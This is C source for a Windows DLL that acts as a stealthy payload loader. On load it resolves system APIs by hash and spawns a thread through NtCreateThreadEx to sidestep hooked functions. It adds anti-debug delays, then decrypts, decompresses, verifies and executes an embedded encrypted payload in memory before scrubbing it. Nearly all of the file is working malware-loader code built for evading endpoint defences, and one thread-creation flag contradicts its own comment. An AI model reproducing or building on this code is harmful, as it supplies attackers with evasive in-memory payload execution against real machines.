static DWORD dw_worker(DW_CTX* ctx) {
    // anti-debug jitter
    DW_PEB* peb = dw_peb();
    if (peb && peb->BeingDebugged) {
        FN_Sleep sl = (FN_Sleep)ctx->fn_Sleep;
        if (sl) sl(2000 + (DWORD)(dw_xr() % 4000));
    }

    DW_CAPSULE_BUF cap = {0};
    if (!dw_load_capsule(ctx, &cap)) return 0;
    if (cap.size < DW_CAPSULE_HEADER) return 0;

    BYTE* p = cap.data;
    // parse header (LE)
    ULONG magic = p[0] | (p[1]<<8) | (p[2]<<16) | (p[3]<<24);
    if (magic != DW_CAPSULE_MAGIC) return 0;
    ULONG version = p[4] | (p[5]<<8) | (p[6]<<16) | (p[7]<<24);
    if (version != DW_CAPSULE_VERSION) return 0;
    ULONG flags = p[8] | (p[9]<<8) | (p[10]<<16) | (p[11]<<24);
    ULONG orig_len = p[12] | (p[13]<<8) | (p[14]<<16) | (p[15]<<24);
    ULONG enc_len = p[16] | (p[17]<<8) | (p[18]<<16) | (p[19]<<24);
    if (cap.size < DW_CAPSULE_HEADER + enc_len) return 0;

    BYTE* key = p + 20;
    BYTE* nonce = p + 52;
    BYTE* sha = p + 64;
    BYTE* ct = p + DW_CAPSULE_HEADER;

    // allocate RW buffer for the body (decrypt in place)
    FN_VirtualAlloc va = (FN_VirtualAlloc)ctx->fn_VirtualAlloc;
    if (!va) return 0;
    BYTE* body = (BYTE*)va(0, enc_len, DW_MEM_COMMIT|DW_MEM_RESERVE, DW_PAGE_READWRITE);
    if (!body) return 0;
    for (ULONG i = 0; i < enc_len; i++) body[i] = ct[i];
    dw_chacha_xor(key, nonce, body, enc_len);

    // inflate if flagged
    BYTE* plain = body;
    ULONG plainlen = enc_len;
    BYTE* inflated = 0;
    if (flags & DW_CAPSULE_FLAG_DEFLATED) {
        inflated = (BYTE*)va(0, orig_len, DW_MEM_COMMIT|DW_MEM_RESERVE, DW_PAGE_READWRITE);
        if (!inflated) return 0;
        unsigned long dl = orig_len, sl = enc_len;
        if (puff(inflated, &dl, body, &sl) != 0) {
            // inflate failed — abort
            return 0;
        }
        plain = inflated;
        plainlen = (ULONG)dl;
        // zero and release the ciphertext body
        for (ULONG i = 0; i < enc_len; i++) body[i] = 0;
        va(body, 0, 0x8000, 0);
    }

    // verify SHA-256
    DW_SHA s; dw_sha_init(&s); dw_sha_update(&s, plain, plainlen);
    BYTE digest[32]; dw_sha_final(&s, digest);
    int ok = 1;
    for (int i = 0; i < 32; i++) if (digest[i] != sha[i]) { ok = 0; break; }
    if (!ok) {
        // tamper — zero and abort
        for (ULONG i = 0; i < plainlen; i++) plain[i] = 0;
        return 0;
    }

    // exec
    dw_exec(ctx, plain, plainlen);

    // best-effort scrub (only reached if payload returned)
    for (ULONG i = 0; i < plainlen; i++) plain[i] = 0;
    return 0;
}

// ============================================================================
// init ctx: resolve ntdll + kernel32 by hash, then resolve the API set.
// ============================================================================
static void dw_init_ctx(DW_CTX* ctx) {
    // ntdll + kernel32 by name hash (no strings needed — the hashes are
    // compile-time constants).
    UINT h_ntdll = dw_hash_ascii_up("ntdll.dll");
    UINT h_kernel32 = dw_hash_ascii_up("kernel32.dll");
    ctx->ntdll = dw_find_module(h_ntdll);
    ctx->kernel32 = dw_find_module(h_kernel32);

    if (ctx->kernel32) {
        ctx->fn_VirtualAlloc         = dw_resolve(ctx->kernel32, DW_H_VIRTUALALLOC);
        ctx->fn_VirtualProtect       = dw_resolve(ctx->kernel32, DW_H_VIRTUALPROTECT);
        ctx->fn_GetModuleFileNameA   = dw_resolve(ctx->kernel32, DW_H_GETMODULEFILENAMEA);
        ctx->fn_CreateFileA          = dw_resolve(ctx->kernel32, DW_H_CREATEFILEA);
        ctx->fn_CreateFileMappingA   = dw_resolve(ctx->kernel32, DW_H_CREATEFILEMAPPINGA);
        ctx->fn_ReadFile             = dw_resolve(ctx->kernel32, DW_H_READFILE);
        ctx->fn_SetFilePointer       = dw_resolve(ctx->kernel32, DW_H_SETFILEPOINTER);
        ctx->fn_GetFileSize          = dw_resolve(ctx->kernel32, DW_H_GETFILESIZE);
        ctx->fn_MapViewOfFile        = dw_resolve(ctx->kernel32, DW_H_MAPVIEWOFFILE);
        ctx->fn_UnmapViewOfFile      = dw_resolve(ctx->kernel32, DW_H_UNMAPVIEWOFFILE);
        ctx->fn_Sleep                = dw_resolve(ctx->kernel32, DW_H_SLEEP);
    }
    if (ctx->ntdll) {
        ctx->fn_NtAllocateVirtualMemory = dw_resolve(ctx->ntdll, DW_H_NTALLOCATEVIRTUALMEMORY);
        ctx->fn_NtProtectVirtualMemory   = dw_resolve(ctx->ntdll, DW_H_NTPROTECTVIRTUALMEMORY);
        ctx->fn_NtFreeVirtualMemory      = dw_resolve(ctx->ntdll, DW_H_NTFREEVIRTUALMEMORY);
        ctx->fn_NtCreateSection          = dw_resolve(ctx->ntdll, DW_H_NTCREATESECTION);
        ctx->fn_NtClose                  = dw_resolve(ctx->ntdll, DW_H_NTCLOSE);
    }
}

// ============================================================================
// DllMain: seed, init ctx, spawn worker on its own thread, return TRUE.
// ============================================================================
typedef LONG (WINAPI* FN_NtCreateThreadEx)(HANDLE*, DWORD, void*, void*,
                                           void*, void*, ULONG, ULONG_PTR,
                                           ULONG_PTR, ULONG_PTR, void*);

static DWORD WINAPI dw_worker_wrap(void* arg) {
    dw_worker((DW_CTX*)arg);
    return 0;
}

// We avoid CreateThread (kernel32, hooked); use NtCreateThreadEx via ntdll.
static void dw_spawn(DW_CTX* ctx) {
    // resolve NtCreateThreadEx by hash
    UINT h = dw_hash_ascii_up("NtCreateThreadEx");
    void* fn = dw_resolve(ctx->ntdll, h);
    if (!fn) return;
    HANDLE hth = 0;
    FN_NtCreateThreadEx ncte = (FN_NtCreateThreadEx)fn;
    ncte(&hth, 0x1FFFFF, 0, (HANDLE)-1, (void*)dw_worker_wrap, ctx,
         0x00000004 /*CREATE_SUSPENDED? no — 0=run immediately*/, 0, 0, 0, 0);
    // thread runs; we don't need the handle
}

BOOL APIENTRY DllMain(HANDLE hModule, DWORD reason, void* reserved) {
    (void)reserved;
    if (reason == 1 /*DLL_PROCESS_ATTACH*/) {
        g_self = (PVOID)hModule;
        dw_seed = ((QWORD)(ULONG_PTR)&hModule) ^ ((QWORD)hModule << 17) ^ 0x9E3779B97F4A7C15ULL;
        if (!dw_seed) dw_seed = 0x2545F4914F6CDD1DULL;
        static DW_CTX ctx;
        dw_init_ctx(&ctx);
        dw_spawn(&ctx);
    }
    return 1;
}
